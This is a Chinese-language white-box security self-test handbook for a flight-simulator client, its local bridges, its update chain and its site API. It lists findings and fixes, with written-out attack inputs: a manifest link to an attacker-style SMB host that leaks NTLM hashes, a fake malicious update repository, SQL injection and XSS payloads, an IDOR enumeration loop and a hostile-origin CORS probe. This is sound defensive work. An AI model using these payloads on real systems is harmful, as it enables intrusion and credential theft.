# 155646 自测手册（白盒补充）：客户端 + 本地桥 + 更新链 + 站点 API

> 与 `security/SELFTEST-CHECKLIST.md` 互补：那份是**黑盒**通用站点清单
> （SQLi/XSS/目录/指纹），这份是**本仓库代码级**的攻击面与检测命令。
> 目标：`TARGET=https://www.xflysim.com`、`API=https://api.xflysim.com`。
> 速率：站点 ≤5 rps，认证接口 ≤1 rps；本地面测试请在自己机器上做。

## 1. 信任边界（先认清"网站"不止一个）

| # | 面 | 入口 | 信任级别 | 谁可以打到 |
|---|---|---|---|---|
| 1 | 站点 API | `api.xflysim.com/pilot/api/...` | 公网 | 任何人 |
| 2 | 内嵌 UI | `webui/dist` + pywebview `js_api` | 本机 | 本机 JS（含**对端数据**渲染） |
| 3 | MConnect 桥 | `127.0.0.1:51002` TCP，换行 JSON | 本机任意进程 | 本机未授权进程 |
| 4 | XConnect 桥 | UDP（见 `docs/BRIDGE_PROTOCOL.md`） | 本机/局域网 | 同网段（取决于绑定） |
| 5 | 更新/软件中心 | 远端 manifest + 包 | **由远端内容驱动本地落盘/执行** | API 或其上游、中间人 |
| 6 | SimBrief / 第三方 | `simbrief.com` | 外部 | 外部返回内容 |

关键结论：**#5 是本项目最高危的面** —— 远端内容最终会变成 `.exe` 覆盖本地文件。

## 2. 白盒发现（代码级，按优先级）

### P1-1 更新链只有 md5，没有签名

`xfly_client/software_update.py:225` 用**清单里同一份 md5** 校验下载包：

```python
if hashlib.md5(data).hexdigest().lower() != release.md5_hex:
```

能改包的人也能改清单 → 完整性等于零；`apply` 阶段直接 `os.replace` 覆盖 exe。

检测（本地假仓库，验证"改包即执行"）：

```bash
# 1) 起一个假 API：latest 返回 md5 = 恶意包的 md5
python -m http.server 8000 --directory ./fake
# 2) 让客户端指向它
python xupdate.py --software-api http://127.0.0.1:8000/latest/0000 --check
python xupdate.py --software-api http://127.0.0.1:8000/latest/0000 --apply
# 3) 期望（当前实现）：落盘成功
```

修复：manifest 用 Ed25519 签名，公钥内置；md5 只作传输校验。

### P1-2 `file:` 协议被接受 → UNC 出站（NTLM 泄漏）

`xfly_client/software_update.py:207`、`update_service.py:159/216` 允许
`file:`；`updater.py:270` 在 Windows 上把 `file://host/share` 拼成 `\\host\share`。
恶意清单里写 `"link": "file://attacker.invalid/share/x.exe"` → 客户端发起 SMB，
Windows 自动送 NTLM 哈希（可离线破解/中继）。

检测：

```bash
# 在受控测试机上把 manifest 的 link 改成 file://<你的监听主机>/x
# 监听端：responder -I eth0   （或 tcpdump port 445）
curl -s "API/softwareVersion/latest/<uuid>" | jq -r .link
```

修复：**清单来源为远端时禁止 `file:`**（仅本地开发开关允许），并对 `file:`
只允许 `localhost`。

### P1-3 本地桥无鉴权（loopback）

`MConnect/src/net.c:35` 绑定 `INADDR_LOOPBACK`（只监听本机，这点是对的），
但 `net.c:101` 起收的是**无令牌的换行 JSON**；任何本机进程都能伪装成客户端，
注入 `Send:*` 指令或伪造飞行数据（地图/站点显示被污染）。

检测（本机）：

```powershell
python -c "import socket,json;s=socket.create_connection(('127.0.0.1',51002),3);s.sendall(b'{\"type\":\"hello\",\"protocol\":1}\n');print(s.recv(4096))"
```

修复：`hello` 带一次性 token（客户端启动时生成、经环境变量/文件传给桥），
桥对无 token 连接直接断开；`Send:` 只接受已握手连接。

### P2-1 对端数据渲染进本机 UI（存储型 XSS 面）

呼号/机型/文本消息来自**网络上的其他飞行员**，会出现在在线列表、日志、
消息抽屉里。当前 `webui/src` **没有** `v-html` / `innerHTML`（Vue 默认转义），
所以现状是安全的 —— 但这是"靠约定"，不是"靠机制"。

检测：

```bash
grep -rn "v-html\|innerHTML\|insertAdjacentHTML\|document.write" webui/src webui/dist/assets/*.js | head
```

修复：加 ESLint 规则禁止 `v-html`；日志/消息组件统一走文本插值。

### P2-2 诊断导出含账号标识

`webapp.py:258` 导出 JSON 到程序目录；`logutil.redact()` 遮 `#AP` 的
CID/密码与 `key=value` 敏感键。检测：

```powershell
# webapp.py:28 把 diagnostics.export 别名成 export_diagnostics_file
python -c "from xfly_client.diagnostics import export; print(export())"
Select-String -Path xflysim-diagnostics-*.json -Pattern 'password|cid|token|secret' -CaseSensitive:$false
```

修复：导出前统一 `_scrub()`（已实现），再加"导出前预览"。

### P2-3 已具备的防线（别误报，附验证方法）

| 防线 | 位置 | 验证 |
|---|---|---|
| 出站 CRLF 注入 | `fsd/link.py:92` 把 `\r\n` 替换为空格 | 构造 `text_message("A","B","hi\r\n#DP1:2")` 走 `link.send`，抓包应只有一条 `#TM` |
| 超长行上限 | `link.py` `MAX_LINE_BYTES=8192` | 发 1MB 无换行数据，应被丢弃并告警一次 |
| zip slip | `updater.safe_rel/safe_join`（`updater.py:125-145`） | 包内 `../../evil.txt` 应抛 `unsafe path` |
| 路径穿越（更新清单） | 同上 + `realpath` 前缀校验 | `..\..\Windows\System32\x` 应被拒 |
| SimBrief 参数注入 | `simbrief.py:64` `quote(u)` | `username=a&json=0` 应被编码成 `%26` |

## 3. 站点 API 黑盒检测（与通用清单重叠部分只列本项目路径）

```bash
# 匿名基线：应 401/403
curl -s -o /dev/null -w '%{http_code}\n' API/pilot/api/fsd/list/allOnlineUser

# 越权 / IDOR：换 token、遍历资源 id
for id in $(seq 1 200); do
  curl -s -H "Authorization: Bearer $TOKEN" "API/pilot/api/user/$id" \
       -o /dev/null -w "$id %{http_code} %{size_download}\n"
done | awk '$2==200 && $3>80'

# 登录 SQLi（报错/时间/布尔三判据）
curl -s -w ' t=%{time_total}\n' API/pilot/api/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"admin'\''-- -","password":"x"}'
sqlmap -u "API/pilot/api/login" --data='{"username":"a","password":"b"}' \
       --headers='Content-Type: application/json' --batch --level=3 --risk=2

# 存储型 XSS：呼号/备注会进在线列表
curl -s -H "Authorization: Bearer $TOKEN" API/pilot/api/... \
     --data 'callsign=<img src=x onerror=alert(1)>'
dalfox url "https://www.xflysim.com/search?q=test" --deep-domxss

# CORS / Cookie / 方法
curl -sSI -H 'Origin: https://evil.invalid' API/pilot/api/fsd/list/allOnlineUser | grep -i access-control
curl -sSI https://www.xflysim.com | grep -i set-cookie
curl -sS -X OPTIONS -i https://www.xflysim.com | sed -n '1,12p'
```

判定：`ACAO: https://evil.invalid` + `ACAC: true` = 可跨站读数据；`Set-Cookie`
缺 `HttpOnly/Secure/SameSite` = XSS 可直接盗会话。

## 4. 执行顺序（两小时内可跑完）

1. `nmap -sV -Pn -p 80,443 HOST` + `httpx -tech-detect`（10 min）
2. 站点：匿名基线 → 越权 → 登录 SQLi → XSS（40 min）
3. 本地：桥无鉴权、更新链假仓库、zip slip（40 min）
4. 客户端：诊断导出脱敏、UI 渲染 grep（15 min）
5. 出报告：每条给 URL/参数/payload/证据/CVSS/修复建议

## 5. 修复优先级

| 级别 | 项 | 动作 |
|---|---|---|
| P0 | 更新包完整性 | Ed25519 签名 + 公钥内置，md5 降级为传输校验 |
| P0 | `file:`/UNC | 远端清单禁用 `file:`；仅 `localhost` 放行 |
| P1 | 本地桥 | hello token 握手，未握手连接丢弃 |
| P1 | 站点鉴权 | 越权/IDOR 回归用例进 CI |
| P2 | UI 渲染 | 禁 `v-html`，日志/消息走文本插值 |
| P2 | 诊断导出 | 预览 + 脱敏回归测试 |